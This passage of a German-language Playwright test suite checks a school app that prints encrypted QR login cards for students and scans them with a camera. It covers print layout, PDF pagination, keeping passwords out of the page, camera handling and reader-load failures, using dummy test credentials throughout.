    test('Druck: QR-Code mindestens 30 mm breit, Ruhezone 4 Module, Fehlerkorrektur M, Schlüssel-Kennung in sehr kleiner Schrift', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler } = await oeffne();
      await ladeSchluessel(page, schluessel);
      // kurze und sehr lange Zugangsdaten: der QR-Code wird feiner, bleibt aber groß genug
      for (const daten of [MAX, { name: 'Lang', klasse: '5a', kennung: 'k'.repeat(60), passwort: 'p'.repeat(80) }]) {
        await fuelleEinzelkarte(page, daten);
        await page.click('#einzel-drucken');
        await page.waitForSelector('#druckbereich[data-bereit="ja"] .karte');
        await page.emulateMedia({ media: 'print' });

        const qr = await leseQrMuster(page.locator('#druckbereich .karte-qr svg'));
        assert.equal(qr.ruhezone, 4);
        assert.equal(qr.kante, qr.module + 8, 'das Bild ist rundum 4 Module größer als der Code');
        assert.equal(qr.dunkelInRuhezone, 0, 'in der Ruhezone liegt kein dunkles Modul');
        assert.equal(qr.hintergrund, `#ffffff ${qr.kante}x${qr.kante}`, 'weißer Grund über die ganze Fläche einschließlich Ruhezone');
        assert.equal(fehlerkorrekturStufe(qr.muster), 'M');
        const bildMm = inMm(qr.breitePx);
        const codeMm = bildMm * qr.module / qr.kante;
        assert.ok(Math.abs(bildMm - 40) <= 0.3, `QR-Bild mit Ruhezone: ${bildMm.toFixed(2)} mm`);
        assert.ok(codeMm >= 30, `der Code selbst (ohne Ruhezone) ist ${codeMm.toFixed(1)} mm breit`);
        assert.ok(bildMm / qr.kante >= 0.5, `ein Modul ist ${(bildMm / qr.kante).toFixed(2)} mm groß`);

        const schrift = await page.$eval('#druckbereich .karte-schluessel', (e) => parseFloat(getComputedStyle(e).fontSize) * 72 / 96);
        assert.ok(schrift <= 5, `Schlüssel-Kennung in ${schrift.toFixed(1)} pt`);
        await page.emulateMedia({ media: 'screen' });
        await geheZu(page, 'einzeln');
      }
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Druck: Schnittlinien, lesbare Kennung und Kontrollmaß lassen sich ein- und ausschalten; der QR-Code bleibt dabei gleich', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler } = await oeffne();
      await ladeSchluessel(page, schluessel);
      await ladeListe(page, klassenliste(4).csv);
      await oeffneDruck(page);
      const fertig = () => bogenFertig(page);
      const linie = () => page.$eval('#druckbereich .karte', (k) => { const s = getComputedStyle(k, '::after'); return s.content !== 'none' && s.borderTopStyle === 'solid' && parseFloat(s.borderTopWidth) > 0; });
      const qrPfade = () => page.$$eval('#druckbereich .karte-qr path', (pfade) => pfade.map((p) => p.getAttribute('d')));
      const vorher = await qrPfade();

      // Voreinstellung: alles an
      assert.equal(await linie(), true, 'Schnittlinien an');
      assert.equal(await page.locator('#druckbereich .karte-kennung').count(), 4);
      assert.equal(await page.locator('#druckbereich .kontrollmass').count(), 1);
      await page.emulateMedia({ media: 'print' }); // gemessen wird, wie es gedruckt würde
      assert.equal(await linie(), true, 'Schnittlinien auch im Druck');
      const mass = await page.$eval('#druckbereich .kontrollmass', (m) => { const r = m.getBoundingClientRect(); const b = m.closest('.bogen').getBoundingClientRect(); return { hoehe: r.height, links: b.left - r.left }; });
      assert.ok(Math.abs(inMm(mass.hoehe) - 100) <= 0.2, `Kontrollmaß: ${inMm(mass.hoehe).toFixed(2)} mm`);
      assert.ok(inMm(mass.links) > 5 && inMm(mass.links) < 15, 'das Kontrollmaß steht im linken Rand neben den Karten');
      assert.match(await page.$eval('#druckbereich .kontrollmass', (m) => m.textContent), /100 mm/);
      await page.emulateMedia({ media: 'screen' }); // die Einstellungen sind nur am Bildschirm zu sehen

      await page.uncheck('#druck-schnittlinien');
      await fertig();
      assert.equal(await linie(), false, 'Schnittlinien aus');

      await page.uncheck('#druck-kennung');
      await fertig();
      assert.equal(await page.locator('#druckbereich .karte-kennung').count(), 0);
      assert.ok(!(await page.$eval('#druckbereich', (b) => b.textContent)).includes('kind1.beispiel'), 'ohne Haken steht die Kennung nicht mehr lesbar auf der Karte');

      await page.uncheck('#druck-kontrollmass');
      await fertig();
      assert.equal(await page.locator('#druckbereich .kontrollmass').count(), 0);

      assert.deepEqual(await qrPfade(), vorher, 'die QR-Codes ändern sich durch die Einstellungen nicht');
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Druck: Das Passwort steht nirgends im Klartext – nicht im Druckbogen und nicht im Rest der Seite', async () => {
      const schluessel = original.neuerSchluessel();
      const { kinder, csv } = klassenliste(23);
      const { context, page, fehler } = await oeffne();
      await ladeSchluessel(page, schluessel);
      await ladeListe(page, csv);
      await page.click('#liste-weiter');
      await bogenFertig(page);
      assert.equal(await page.$eval('#druckbereich', (b) => b.dataset.karten), '23');

      // Alles, was im Druckbogen steht: sichtbarer Text, Quelltext einschließlich aller Attribute, auch in Schattenbäumen
      const bogen = await page.$eval('#druckbereich', (b) => ({ html: b.outerHTML, text: b.textContent, attribute: Array.from(b.querySelectorAll('*'), (e) => Array.from(e.attributes, (a) => a.value).join('\n')).join('\n') }));
      const seite = await page.content();
      for (const kind of kinder) {
        for (const [wo, inhalt] of Object.entries(bogen)) assert.ok(!inhalt.includes(kind.passwort), `Passwort von ${kind.kennung} im Druckbogen (${wo})`);
        assert.ok(!seite.includes(kind.passwort), `Passwort von ${kind.kennung} irgendwo in der Seite`);
        assert.ok(bogen.text.includes(kind.kennung), 'die Kennung dagegen steht (einschaltbar) auf der Karte');
      }
      // Gegenprobe: Die Prüfung würde ein Passwort im Bogen wirklich finden – im Text auch dann, wenn es (wie die
      // Kennung, die nach dem Punkt umbrechen darf) durch ein Element unterbrochen wäre.
      assert.ok(bogen.html.includes('Schlüssel ') && bogen.html.includes('kind23.<wbr>beispiel') && bogen.text.includes('kind23.beispiel'));
      assert.ok(bogen.attribute.includes('karte-wert'));

      // Einzelne Karte: Das Passwort steht nur im Eingabefeld der Lehrkraft, nicht im Druckbogen.
      await fuelleEinzelkarte(page, { ...MAX, passwort: 'Einzel-Geheimnis-9911' });
      await page.click('#einzel-drucken');
      await page.waitForSelector('#druckbereich[data-bereit="ja"] .karte');
      assert.equal(await page.$eval('#druckbereich', (b) => b.dataset.karten), '1');
      assert.ok(!(await page.$eval('#druckbereich', (b) => b.outerHTML + b.textContent)).includes('Einzel-Geheimnis-9911'));
      assert.ok(!(await page.content()).includes('Einzel-Geheimnis-9911'));
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Druck: Auswahl zwischen Klassenliste und einzelner Karte; ohne Schlüssel oder ohne Karten ist der Druck-Knopf gesperrt', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler } = await oeffne({ vorher: (context) => context.addInitScript(() => { window.__gedruckt = 0; window.print = () => { window.__gedruckt++; }; }) });
      await oeffneDruck(page);
      assert.ok(await page.isDisabled('#druck-starten'));
      assert.match(await page.innerText('#druck-hinweis'), /Schul-Schlüssel gebraucht/);

      await ladeSchluessel(page, schluessel);
      await oeffneDruck(page);
      assert.ok(await page.isDisabled('#druck-starten'));
      assert.match(await page.innerText('#druck-hinweis'), /noch nichts zu drucken/);

      await ladeListe(page, klassenliste(12).csv, '5a.csv');
      await fuelleEinzelkarte(page, MAX);
      await oeffneDruck(page);
      assert.equal(await page.isChecked('#druck-quelle-liste'), true);
      assert.match(await page.innerText('#druck-quelle-liste-text'), /Klassenliste – 12 Karten \(5a\.csv\)/);
      assert.equal(await page.$eval('#druckbereich', (b) => `${b.dataset.karten}/${b.dataset.seiten}`), '12/2');

      await page.check('#druck-quelle-einzel');
      await bogenFertig(page, '[data-karten="1"]');
      assert.match(await page.innerText('#druck-umfang'), /1 Karte auf 1 Blatt/);
      await page.check('#druck-quelle-liste');
      await bogenFertig(page, '[data-karten="12"]');

      // Der Knopf öffnet das Druckfenster des Browsers (hier abgefangen, damit kein Fenster aufgeht)
      await page.click('#druck-starten');
      assert.equal(await page.evaluate(() => window.__gedruckt), 1);

      // Schlüssel entfernen -> nichts mehr druckbar
      page.on('dialog', (d) => d.accept());
      await geheZu(page, 'schluessel');
      await page.click('#schluessel-entfernen');
      await oeffneDruck(page);
      assert.ok(await page.isDisabled('#druck-starten'));
      assert.equal(await page.locator('#druckbereich .karte').count(), 0);
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Karte: Die lesbare Kennung steht in einer Zeile, solange es geht – sonst bricht sie nach einem Punkt, Strich oder @ um statt mitten im Wort', async () => {
      const { context, page, fehler } = await oeffne();
      await ladeSchluessel(page, original.neuerSchluessel());
      // Wie steht die Kennung auf der Karte? Zeile für Zeile, so wie sie gesetzt wurde.
      const gesetzt = () => page.$eval('#einzel-vorschau .karte-wert', (wert) => {
        const zeilen = new Map(); // obere Kante der Zeile -> Text dieser Zeile
        let mittenImWort = false;
        const lauf = document.createTreeWalker(wert, NodeFilter.SHOW_TEXT);
        for (let knoten = lauf.nextNode(); knoten; knoten = lauf.nextNode()) {
          const bereich = document.createRange();
          bereich.selectNodeContents(knoten);
          const kaesten = Array.from(bereich.getClientRects()).filter((k) => k.width > 0);
          if (kaesten.length !== 1) mittenImWort = true; // dieses Stück wurde über mehrere Zeilen verteilt
          const oben = Math.round(kaesten[0].top);
          zeilen.set(oben, (zeilen.get(oben) ?? '') + knoten.data);
        }
        return {
          zeilen: [...zeilen.entries()].sort((a, b) => a[0] - b[0]).map(([, text]) => text), mittenImWort,
          text: wert.textContent, schriftPt: Math.round(parseFloat(getComputedStyle(wert).fontSize) * 72 / 96 * 10) / 10,
        };
      });
      for (const [kennung, zeilen, schriftPt] of [
        ['mia.musterfrau', ['mia.musterfrau'], 7.5],
        ['maximilian.mustermann', ['maximilian.mustermann'], 7.5], // 21 Zeichen: noch in normaler Größe
        ['annalena.schmidtmueller', ['annalena.schmidtmueller'], 6.5], // 23 Zeichen: etwas kleiner, dafür in einer Zeile
        ['alexander.schmidt-mueller', ['alexander.schmidt-mueller'], 6.5], // 25 Zeichen
        ['alexander.schmidt-mueller1', ['alexander.schmidt-', 'mueller1'], 7.5], // 26 Zeichen: zwei Zeilen, Umbruch nach dem Strich
        ['maximilian.alexander.beispielhausen', ['maximilian.alexander.', 'beispielhausen'], 7.5],
        ['vorname.nachname@schule.example', ['vorname.nachname@', 'schule.example'], 7.5],
        ['lang_mit_unterstrich_und_ziffern_2031', ['lang_mit_unterstrich_', 'und_ziffern_2031'], 7.5],
      ]) {
        await fuelleEinzelkarte(page, { ...MAX, kennung });
        const satz = await gesetzt();
        assert.equal(satz.text, kennung, 'auf der Karte steht genau die Kennung – ohne zusätzliche Zeichen');
        assert.deepEqual(satz.zeilen, zeilen, kennung);
        assert.equal(satz.mittenImWort, false, kennung);
        assert.equal(satz.schriftPt, schriftPt, kennung);
        assert.ok((await page.innerText('#einzel-vorschau .karte')).replace(/\s/g, '').includes(kennung), 'auch beim Markieren und Kopieren bleibt die Kennung ganz');
      }
      // Ohne jedes Trennzeichen bleibt nur der Umbruch mitten im Wort – nichts wird abgeschnitten.
      await fuelleEinzelkarte(page, { ...MAX, kennung: 'x'.repeat(60) });
      const ohneTrenner = await gesetzt();
      assert.equal(ohneTrenner.text, 'x'.repeat(60));
      assert.equal(ohneTrenner.mittenImWort, true);
      assert.ok(await page.$eval('#einzel-vorschau .karte-text', (t) => t.scrollWidth <= t.clientWidth + 1 && t.scrollHeight <= t.clientHeight + 1));
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Druck über das Menü des Browsers (⌘P bzw. Strg+P): Ein leerer oder gerade veralteter Bogen kommt nicht unbemerkt aufs Papier', async () => {
      const { context, page, fehler } = await oeffne();
      const druckbild = () => page.$eval('#druckbereich', (bereich) => ({
        hinweis: getComputedStyle(bereich, '::before').content,
        blaetter: Array.from(bereich.querySelectorAll('.blatt')).filter((blatt) => getComputedStyle(blatt).display !== 'none').length,
      }));
      const KEIN_HINWEIS = /^(none|normal|)$/;

      // noch nichts zu drucken: Auf dem Papier stünde eine Erklärung statt eines leeren Blatts
      await page.emulateMedia({ media: 'print' });
      assert.match((await druckbild()).hinweis, /Hier gibt es noch nichts zu drucken/);
      await page.emulateMedia({ media: 'screen' });
      assert.match((await druckbild()).hinweis, KEIN_HINWEIS, 'am Bildschirm gibt es diesen Text nicht');

      // fertiger Bogen: nur die Karten
      await ladeSchluessel(page, original.neuerSchluessel());
      await ladeListe(page, klassenliste(3).csv);
      await oeffneDruck(page);
      await page.emulateMedia({ media: 'print' });
      assert.deepEqual({ ...(await druckbild()), hinweis: KEIN_HINWEIS.test((await druckbild()).hinweis) }, { hinweis: true, blaetter: 1 });

      // Der Augenblick, in dem die Seite den Bogen neu aufbaut (hier festgehalten): Die alten Karten werden nicht gedruckt.
      await page.$eval('#druckbereich', (bereich) => { bereich.dataset.bereit = 'nein'; });
      const veraltet = await druckbild();
      assert.match(veraltet.hinweis, /gerade neu aufgebaut/);
      assert.equal(veraltet.blaetter, 0);
      assert.deepEqual(fehler, []);
      await context.close();
    });

    if (engineName === 'Chromium') {
      test('Druck als PDF (nur Chromium kann das ohne Fenster): Blattgröße A4 und richtige Seitenzahl – 1, 10, 11, 20, 21 und 23 Karten', async () => {
        const schluessel = original.neuerSchluessel();
        const { context, page, fehler } = await oeffne();
        await ladeSchluessel(page, schluessel);
        for (const [anzahl, seitenSoll] of [[1, 1], [10, 1], [11, 2], [20, 2], [21, 3], [23, 3]]) {
          await ladeListe(page, klassenliste(anzahl).csv);
          await page.click('#liste-weiter');
          await bogenFertig(page, `[data-karten="${anzahl}"]`);
          const { seiten, boxen } = pdfSeiten(await page.pdf({ preferCSSPageSize: true }));
          assert.equal(seiten, seitenSoll, `${anzahl} Karten -> ${seitenSoll} Seite(n) im PDF`);
          assert.equal(Number(await page.$eval('#druckbereich', (b) => b.dataset.seiten)), seitenSoll, 'die Seite kündigt dieselbe Seitenzahl an');
          assert.equal(boxen.length, seitenSoll);
          for (const box of boxen) {
            assert.ok(Math.abs(box.breiteMm - 210) <= 0.5 && Math.abs(box.hoeheMm - 297) <= 0.5, `A4 hochkant: ${box.breiteMm.toFixed(1)} × ${box.hoeheMm.toFixed(1)} mm`);
          }
        }
        assert.deepEqual(fehler, []);
        await context.close();
      });

      test('Druck als PDF: auch wenn ein Browser eigene Ränder von 9 mm setzt (wie ältere Safari-Versionen), bleiben es 3 Seiten; der Umbruch nach je 10 Karten ist fest eingebaut', async () => {
        // Nachgestellt in Chromium: Die Rand-Angabe der App wird durch 9 mm rundum ersetzt. Dafür muss der Test
        // eine eigene Stil-Angabe einschleusen dürfen, was die App sonst verbietet (bypassCSP gilt nur für diesen Test).
        const schluessel = original.neuerSchluessel();
        const { context, page } = await oeffne({ kontext: { bypassCSP: true } });
        await ladeSchluessel(page, schluessel);
        await ladeListe(page, klassenliste(23).csv);
        await page.click('#liste-weiter');
        await bogenFertig(page, '[data-karten="23"]');
        await page.addStyleTag({ content: '@page { margin: 9mm; }' });
        assert.equal(pdfSeiten(await page.pdf({ preferCSSPageSize: true })).seiten, 3);
        // Gegenprobe: Mit 15 mm Rand passen keine 5 Reihen mehr auf ein Blatt – die Messung reagiert also wirklich auf Ränder.
        await page.addStyleTag({ content: '@page { margin: 15mm; }' });
        assert.ok(pdfSeiten(await page.pdf({ preferCSSPageSize: true })).seiten > 3);

        // Der Umbruch nach je 10 Karten ist fest eingebaut. Er entsteht nicht bloß dadurch, dass auf ein A4-Blatt nur
        // fünf Reihen passen: Auch auf viel höherem Papier (A3 – dort hätten sieben Reihen Platz) beginnt nach 10 Karten ein neues Blatt.
        await page.addStyleTag({ content: '@page { size: A3 portrait; margin: 10mm 0; }' });
        const a3 = pdfSeiten(await page.pdf({ preferCSSPageSize: true }));
        assert.ok(a3.boxen.length > 0 && a3.boxen.every((box) => Math.abs(box.hoeheMm - 420) <= 1 && Math.abs(box.breiteMm - 297) <= 1), 'dieses PDF hat wirklich A3-Blätter');
        assert.equal(a3.seiten, 3, '23 Karten ergeben auch auf A3 drei Blätter (10 + 10 + 3)');
        await context.close();
      });
    }

    // ------------------------------------------------------------------------------------------
    // E. Karte prüfen
    // ------------------------------------------------------------------------------------------

    test('Karte prüfen: Karte vor der Kamera -> Kennung erscheint, Passwort bleibt verdeckt und zeigt sich nur beim Gedrückthalten', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler, foto } = await oeffne({ vorher: (context) => context.addInitScript(falscheKamera) });
      await ladeSchluessel(page, schluessel);
      const daten = { name: 'Jürgen Müßig', klasse: '5a', kennung: 'jürgen.müßig', passwort: 'Kamera-Geheimnis-4711' };
      await fuelleEinzelkarte(page, daten);
      const kartenBild = (await foto(page.locator('#einzel-vorschau .karte-qr svg'))).toString('base64');
      await page.click('#einzel-leeren'); // danach steht das Passwort in keinem Eingabefeld mehr

      await geheZu(page, 'pruefen');
      // die ehrliche Erklärung neben dem Leser
      const erklaerung = await page.innerText('#tab-pruefen .erklaerung');
      assert.match(erklaerung, /Weil sie es nicht darf/);
      assert.match(erklaerung, /Kurzbefehl/);
      assert.match(erklaerung, /Anmeldeprogramm/);

      await page.click('#pruefen-start');
      await page.waitForFunction(() => document.documentElement.dataset.kamera === 'an');
      assert.ok(await page.isVisible('#pruefen-video'));
      assert.match(await page.innerText('#pruefen-status'), /Halten Sie die Karte/);
      assert.ok(await page.isHidden('#pruefen-ergebnis'), 'ohne Karte gibt es noch kein Ergebnis');

      await page.evaluate((b) => window.__kamera.zeige(b), kartenBild);
      await page.waitForSelector('#pruefen-ergebnis[data-ergebnis="OK"]');
      assert.match(await page.innerText('#pruefen-urteil'), /Die Karte ist in Ordnung/);
      assert.equal(await page.innerText('#pruefen-kennung'), daten.kennung);
      assert.match(await page.innerText('#pruefen-schluessel'), new RegExp(`^${await original.schluesselKennung(schluessel)} – passt`));
      assert.match(await page.innerText('#pruefen-passwort'), /^•+$/, 'das Passwort ist verdeckt');
      assert.ok(!(await page.content()).includes(daten.passwort), 'das Passwort steht nicht in der Seite');

      // gedrückt halten (Maus/Finger) -> sichtbar; loslassen -> wieder verdeckt
      await page.locator('#pruefen-halten').scrollIntoViewIfNeeded();
      const knopf = await page.locator('#pruefen-halten').boundingBox();
      await page.mouse.move(knopf.x + knopf.width / 2, knopf.y + knopf.height / 2);
      await page.mouse.down();
      await page.waitForFunction((p) => document.querySelector('#pruefen-passwort').textContent === p, daten.passwort);
      await page.mouse.up();
      await page.waitForFunction(() => /^•+$/.test(document.querySelector('#pruefen-passwort').textContent));
      // dasselbe mit der Leertaste
      await page.focus('#pruefen-halten');
      await page.keyboard.down('Space');
      assert.equal(await page.innerText('#pruefen-passwort'), daten.passwort);
      await page.keyboard.up('Space');
      assert.match(await page.innerText('#pruefen-passwort'), /^•+$/);

      // Nächste Karte: einfach davorhalten – das Ergebnis wechselt von selbst (hier eine Karte, die mit dem
      // Original aus shared/ erzeugt wurde: Die App liest also auch Karten, die sie nicht selbst gemacht hat).
      const zweite = qrPng(await original.verschluesseln({ u: 'zweite.karte', p: 'Zweites-Geheimnis-2' }, schluessel));
      await page.evaluate((b) => window.__kamera.zeige(b), zweite.toString('base64'));
      await page.waitForFunction(() => document.querySelector('#pruefen-kennung').textContent === 'zweite.karte');
      assert.match(await page.innerText('#pruefen-passwort'), /^•+$/);
      assert.match(await page.innerText('#pruefen-status'), /nächste Karte/);

      // "Ergebnis ausblenden": Die Karte, die noch im Bild ist, wird nicht sofort wieder angezeigt …
      await page.click('#pruefen-weiter');
      assert.ok(await page.isHidden('#pruefen-ergebnis'));
      assert.equal(await page.innerText('#pruefen-kennung'), '');
      await page.waitForTimeout(500);
      assert.ok(await page.isHidden('#pruefen-ergebnis'), 'eine halbe Sekunde später ist das Ergebnis noch ausgeblendet');
      // … bleibt sie aber liegen, wird sie nach kurzer Zeit erneut gelesen.
      await page.waitForSelector('#pruefen-ergebnis[data-ergebnis="OK"]');
      assert.equal(await page.innerText('#pruefen-kennung'), 'zweite.karte');
      await page.evaluate(() => window.__kamera.leere());
      await page.click('#pruefen-weiter');
      assert.ok(await page.isHidden('#pruefen-ergebnis'));

      // Bereich verlassen -> Kamera aus, nichts läuft im Hintergrund weiter
      assert.equal(await page.evaluate(() => window.__kamera.laufendeSpuren()), 1);
      await geheZu(page, 'schluessel');
      assert.equal(await page.evaluate(() => document.documentElement.dataset.kamera), 'aus');
      assert.equal(await page.evaluate(() => window.__kamera.laufendeSpuren()), 0, 'der Videostrom wurde beendet');
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Karte prüfen: anderer Schlüssel, fremder QR-Code, kein Schlüssel geladen, Foto statt Kamera, Kamera verweigert', async () => {
      const schluessel = original.neuerSchluessel();
      let anderer = original.neuerSchluessel();
      while ((await original.schluesselKennung(anderer)) === (await original.schluesselKennung(schluessel))) anderer = original.neuerSchluessel();
      const karte = qrPng(await original.verschluesseln({ u: MAX.kennung, p: MAX.passwort }, schluessel));
      const fremdeKarte = qrPng(await original.verschluesseln({ u: 'fremd.kind', p: 'Fremd-Pw-1' }, anderer));
      const keinKartenCode = qrPng('https://example.org/irgendein-anderer-qr-code');

      const { context, page, fehler } = await oeffne({ vorher: (context) => context.addInitScript(falscheKamera) });
      const zeige = async (png, erwartet) => {
        await page.evaluate((b) => window.__kamera.zeige(b), png.toString('base64'));
        await page.waitForSelector(`#pruefen-ergebnis[data-ergebnis="${erwartet}"]`);
        const urteil = await page.innerText('#pruefen-urteil');
        await page.evaluate(() => window.__kamera.leere());
        await page.click('#pruefen-weiter');
        return urteil;
      };

      // ohne Schlüssel: Karte wird als solche erkannt, aber nicht geöffnet
      await geheZu(page, 'pruefen');
      await page.click('#pruefen-start');
      await page.waitForFunction(() => document.documentElement.dataset.kamera === 'an');
      assert.match(await zeige(karte, 'KEIN_SCHLUESSEL'), new RegExp(`Anmeldekarte \\(Schlüssel-Kennung ${await original.schluesselKennung(schluessel)}\\).*zuerst den Schul-Schlüssel`));
      assert.ok(await page.isHidden('#pruefen-daten'));

      // mit Schlüssel
      await ladeSchluessel(page, schluessel);
      await geheZu(page, 'pruefen');
      await page.click('#pruefen-start');
      await page.waitForFunction(() => document.documentElement.dataset.kamera === 'an');
      assert.match(await zeige(fremdeKarte, 'ANDERER_SCHLUESSEL'), new RegExp(`anderen Schul-Schlüssel \\(auf der Karte: ${await original.schluesselKennung(anderer)}, geladen: ${await original.schluesselKennung(schluessel)}\\)`));
      assert.match(await zeige(keinKartenCode, 'KEIN_BYCS_CODE'), /keine Anmeldekarte/);
      assert.match(await zeige(karte, 'OK'), /in Ordnung/);
      await page.click('#pruefen-stopp');
      assert.equal(await page.evaluate(() => document.documentElement.dataset.kamera), 'aus');
      assert.equal(await page.evaluate(() => window.__kamera.laufendeSpuren()), 0);

      // Foto statt Kamera
      await page.setInputFiles('#pruefen-bild', { name: 'karte.png', mimeType: 'image/png', buffer: karte });
      await page.waitForSelector('#pruefen-ergebnis[data-ergebnis="OK"]');
      assert.equal(await page.innerText('#pruefen-kennung'), MAX.kennung);
      assert.match(await page.innerText('#pruefen-passwort'), /^•+$/);
      // Foto ohne QR-Code
      await page.setInputFiles('#pruefen-bild', { name: 'leer.png', mimeType: 'image/png', buffer: weissesPng() });
      await page.waitForFunction(() => /kein QR-Code gefunden/.test(document.querySelector('#pruefen-status').textContent));
      assert.ok(await page.isHidden('#pruefen-ergebnis'), 'das vorige Ergebnis bleibt nicht stehen');

      // Kamera verweigert / nicht vorhanden -> verständliche Meldung, kein Absturz
      for (const [name, muster] of [['NotAllowedError', /nicht freigegeben/], ['NotFoundError', /keine Kamera gefunden/], ['NotReadableError', /lässt sich gerade nicht benutzen/]]) {
        await page.evaluate((n) => { window.__kamera.fehler = n; }, name);
        await page.click('#pruefen-start');
        await page.waitForFunction((m) => new RegExp(m).test(document.querySelector('#pruefen-status').textContent), muster.source);
        assert.equal(await page.evaluate(() => document.documentElement.dataset.kamera), 'aus');
        assert.ok(await page.isVisible('#pruefen-start'));
      }
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Karte prüfen: Die Kamera bleibt nie unbemerkt eingeschaltet (Doppelklick; Bereich verlassen, während der Browser noch um Erlaubnis fragt)', async () => {
      const { context, page, fehler } = await oeffne({ vorher: (context) => context.addInitScript(falscheKamera) });
      const kamera = () => page.evaluate(() => ({ zustand: document.documentElement.dataset.kamera, aufrufe: window.__kamera.aufrufe, laufend: window.__kamera.laufendeSpuren() }));
      await geheZu(page, 'pruefen');
      await page.evaluate(() => { window.__kamera.verzoegerung = 250; });

      // Doppelklick auf "Kamera starten": zwei Anfragen an die Kamera, aber nur EIN Videostrom bleibt an
      await page.click('#pruefen-start');
      assert.equal((await kamera()).zustand, 'startet');
      await page.click('#pruefen-start');
      await page.waitForFunction(() => document.documentElement.dataset.kamera === 'an');
      await page.waitForTimeout(400);
      assert.deepEqual(await kamera(), { zustand: 'an', aufrufe: 2, laufend: 1 });
      await page.click('#pruefen-stopp');
      assert.deepEqual(await kamera(), { zustand: 'aus', aufrufe: 2, laufend: 0 });

      // Bereich verlassen, bevor die Kamera da ist: Sie wird gar nicht erst eingeschaltet gelassen
      await page.click('#pruefen-start');
      await geheZu(page, 'einzeln');
      assert.equal((await kamera()).zustand, 'aus');
      await page.waitForTimeout(600); // inzwischen hätte der Browser die Kamera geliefert
      assert.deepEqual(await kamera(), { zustand: 'aus', aufrufe: 3, laufend: 0 });
      assert.ok(await page.$eval('#pruefen-video', (v) => v.srcObject === null));

      // "Kamera stoppen" während des Einschaltens gibt es nicht als Knopf – aber die Seite in den Hintergrund zu legen, stoppt ebenfalls
      await geheZu(page, 'pruefen');
      await page.click('#pruefen-start');
      await page.evaluate(() => { Object.defineProperty(document, 'hidden', { value: true, configurable: true }); document.dispatchEvent(new Event('visibilitychange')); });
      await page.waitForTimeout(600);
      assert.deepEqual(await kamera(), { zustand: 'aus', aufrufe: 4, laufend: 0 });
      await page.evaluate(() => { delete document.hidden; });

      // Eine abgelehnte Kamera-Anfrage, die schon überholt ist, erzeugt keine Fehlermeldung mehr
      await page.evaluate(() => { window.__kamera.fehler = 'NotAllowedError'; });
      await page.click('#pruefen-start');
      await geheZu(page, 'einzeln');
      await page.waitForTimeout(600);
      await geheZu(page, 'pruefen');
      assert.ok(await page.isHidden('#pruefen-status'), 'keine verspätete Meldung');
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Karte prüfen: Auch eine weiter entfernt gehaltene Karte wird gelesen – die Bildmitte wird in voller Auflösung ausgewertet', async () => {
      // Eine Kamera mit sehr hoher Auflösung (2560 × 1440). Der QR-Code ist im Bild nur 147 Pixel breit (3 Pixel je
      // Modul) – wie bei einer Karte, die weit weg gehalten wird. Würde das ganze Bild nur verkleinert ausgewertet
      // (auf 960 Pixel Breite), bliebe gut 1 Pixel je Modul übrig: unlesbar.
      const schluessel = original.neuerSchluessel();
      const karte = qrPng(await original.verschluesseln({ u: MAX.kennung, p: MAX.passwort }, schluessel), 3);
      const { context, page, fehler } = await oeffne({ vorher: (context) => context.addInitScript(falscheKamera, { breite: 2560, hoehe: 1440, unverkleinert: true }) });
      await ladeSchluessel(page, schluessel);
      await geheZu(page, 'pruefen');
      await page.click('#pruefen-start');
      await page.waitForFunction(() => document.documentElement.dataset.kamera === 'an');
      assert.deepEqual(await page.$eval('#pruefen-video', (v) => [v.videoWidth, v.videoHeight]), [2560, 1440]);
      await page.evaluate((b) => window.__kamera.zeige(b), karte.toString('base64'));
      await page.waitForSelector('#pruefen-ergebnis[data-ergebnis="OK"]', { timeout: 10000 });
      assert.equal(await page.innerText('#pruefen-kennung'), MAX.kennung);
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Karte prüfen: Der QR-Leser wird nach dem Start im Hintergrund geholt; fehlt er, gibt es eine klare Meldung und einen neuen Versuch', async () => {
      // 1. Normalfall: Kurz nach dem Start ist der Leser da, ohne dass der Bereich "Karte prüfen" geöffnet wurde.
      const normal = await oeffne();
      await normal.page.waitForFunction(() => typeof globalThis.jsQR === 'function', null, { timeout: 10000 });
      assert.equal(await normal.page.evaluate(() => document.body.dataset.tab), 'schluessel');
      assert.deepEqual(normal.fehler, []);
      await normal.context.close();

      // 2. Die Datei des Lesers ist nicht erreichbar (z. B. Verbindung zum Webserver abgerissen).
      const karte = qrPng(await original.verschluesseln({ u: MAX.kennung, p: MAX.passwort }, original.neuerSchluessel()));
      const { context, page } = await oeffne({
        vorher: async (context) => {
          await context.addInitScript(falscheKamera);
          await context.route('**/vendor/jsQR.js', (route) => route.abort());
        },
      });
      await geheZu(page, 'pruefen');
      await page.click('#pruefen-start');
      await page.waitForFunction(() => /QR-Leser konnte nicht geladen werden/.test(document.querySelector('#pruefen-status').textContent));
      assert.equal(await page.evaluate(() => document.documentElement.dataset.kamera), 'aus');
      assert.equal(await page.evaluate(() => window.__kamera.laufendeSpuren()), 0, 'ohne Leser bleibt die Kamera aus');
      // auch beim Foto: dieselbe Meldung statt "kein QR-Code gefunden"
      assert.ok(await page.isHidden('#pruefen-stopp') && await page.isVisible('#pruefen-start'), 'die Seite steht wieder auf „Kamera starten“');
      await page.setInputFiles('#pruefen-bild', { name: 'karte.png', mimeType: 'image/png', buffer: karte });
      await page.waitForFunction(() => /QR-Leser konnte nicht geladen werden/.test(document.querySelector('#pruefen-status').textContent));
      assert.ok(await page.isHidden('#pruefen-ergebnis'));

      // 3. Die Verbindung ist wieder da: Ein neuer Versuch gelingt, ohne die Seite neu zu laden.
      await context.unroute('**/vendor/jsQR.js');
      await page.click('#pruefen-start');
      await page.waitForFunction(() => document.documentElement.dataset.kamera === 'an');
      await page.evaluate((b) => window.__kamera.zeige(b), karte.toString('base64'));
      await page.waitForSelector('#pruefen-ergebnis[data-ergebnis="KEIN_SCHLUESSEL"]');
      await context.close();
    });

    // ------------------------------------------------------------------------------------------
    // Bedienung und Start
